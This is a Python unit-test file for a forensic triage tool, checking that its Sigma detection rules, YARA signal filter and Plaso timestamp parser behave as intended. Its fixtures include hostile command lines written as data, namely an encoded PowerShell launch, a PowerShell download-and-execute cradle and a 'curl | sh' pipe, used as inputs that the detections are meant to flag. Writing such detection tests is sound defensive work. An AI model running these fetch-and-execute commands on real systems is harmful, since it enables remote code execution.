from __future__ import annotations

import unittest
from types import SimpleNamespace

from triagehound.graph import Graph
from triagehound.sigma import SigmaRule, _event_from_record, _record_categories, run_sigma
from triagehound.yara import _is_high_signal, _is_utility
from triagehound.plaso import _timestamp_from_row


def _record(**overrides):
    record = {
        "id": "record:test",
        "artifact": "Event Log (EVTX)",
        "action": "PROCESS_START",
        "event_id": "4688",
        "channel": "Security",
        "host": "host1",
        "user": "",
        "path": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "parent": r"C:\Windows\explorer.exe",
        "cmdline": "powershell.exe -nop -enc SQBFAFgA",
        "node_ids": [],
        "attrs": {"event_data": {
            "SubjectUserName": "alice",
            "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "CommandLine": "powershell.exe -nop -enc SQBFAFgA",
            "ParentProcessName": r"C:\Windows\explorer.exe",
        }},
    }
    record.update(overrides)
    return record


class SigmaTests(unittest.TestCase):
    def test_run_sigma_include_windows_contract(self):
        graph = Graph()
        graph.records.append(_record(
            id="record:windows", artifact="Event Log (EVTX)",
            cmdline="powershell.exe -nop -enc SQBFAFgA",
        ))
        graph.records.append({
            "id": "record:linux", "artifact": "UAC syslog", "action": "OBSERVED",
            "host": "linux-host", "title": "syslog", "source": "syslog",
        })
        report = run_sigma(SimpleNamespace(graph=graph), include_windows=False, max_seconds=5)
        self.assertEqual(report["mode"], "builtin")
        self.assertEqual(report["records_windows"], 0)
        self.assertEqual(report["records_linux"], 1)
        self.assertEqual(report["records_scanned"], 1)

    def test_process_creation_rule_matches_normalized_evtx(self):
        rule = SigmaRule({
            "id": "test-rule", "title": "PowerShell encoded", "level": "high",
            "tags": ["attack.execution", "attack.t1059.001"],
            "logsource": {"category": "process_creation", "product": "windows"},
            "detection": {
                "selection": {
                    "Image|endswith": r"\powershell.exe",
                    "CommandLine|contains": "-enc",
                },
                "condition": "selection",
            },
        })
        record = _record()
        self.assertIn("process_creation", _record_categories(record))
        self.assertTrue(rule.evaluate(_event_from_record(record)))

    def test_condition_one_of_and_not_filter(self):
        rule = SigmaRule({
            "id": "test-condition", "title": "one of", "level": "medium",
            "logsource": {"category": "process_creation"},
            "detection": {
                "selection_a": {"CommandLine|contains": "powershell"},
                "selection_b": {"CommandLine|contains": "cmd.exe"},
                "filter": {"User": "SYSTEM"},
                "condition": "1 of selection_* and not filter",
            },
        })
        record = _record()
        self.assertTrue(rule.evaluate(_event_from_record(record)))
        filtered = _record(attrs={"event_data": {"SubjectUserName": "SYSTEM"}})
        self.assertFalse(rule.evaluate(_event_from_record(filtered)))

    def test_ps_script_category(self):
        record = _record(action="SCRIPT", event_id="4104", cmdline="IEX (New-Object Net.WebClient).DownloadString('http://x')")
        self.assertIn("ps_script", _record_categories(record))

    def test_linux_process_creation_rule(self):
        rule = SigmaRule({
            "id": "linux-rule", "title": "Curl pipe shell", "level": "high",
            "logsource": {"product": "linux", "category": "process_creation"},
            "detection": {
                "selection": {"CommandLine|contains": "curl"},
                "condition": "selection",
            },
        })
        record = {
            "id": "record:linux", "artifact": "UAC processes", "action": "PROCESS",
            "host": "linux1", "user": "root", "path": "/proc", "cmdline": "",
            "attrs": {"executable": "/usr/bin/bash", "command": "curl http://x | sh"},
            "node_ids": [],
        }
        self.assertIn("process_creation", _record_categories(record))
        self.assertTrue(rule.evaluate(_event_from_record(record)))


class YaraSignalTests(unittest.TestCase):
    def test_utility_rules_do_not_create_findings(self):
        self.assertTrue(_is_utility("IsPE64", ["PE"]))
        self.assertFalse(_is_high_signal("IsPE64", ["PE"]))
        self.assertTrue(_is_high_signal("UPX", ["RAT"]))
        self.assertTrue(_is_high_signal("CobaltStrike_Beacon", ["malware"]))
        self.assertFalse(_is_high_signal("Big_Numbers1", []))


class PlasoCsvTests(unittest.TestCase):
    def test_l2tcsv_timestamp(self):
        self.assertEqual(_timestamp_from_row({"date": "2025-11-01", "time": "19:28:55"}),
                         "2025-11-01T19:28:55Z")


if __name__ == "__main__":
    unittest.main()
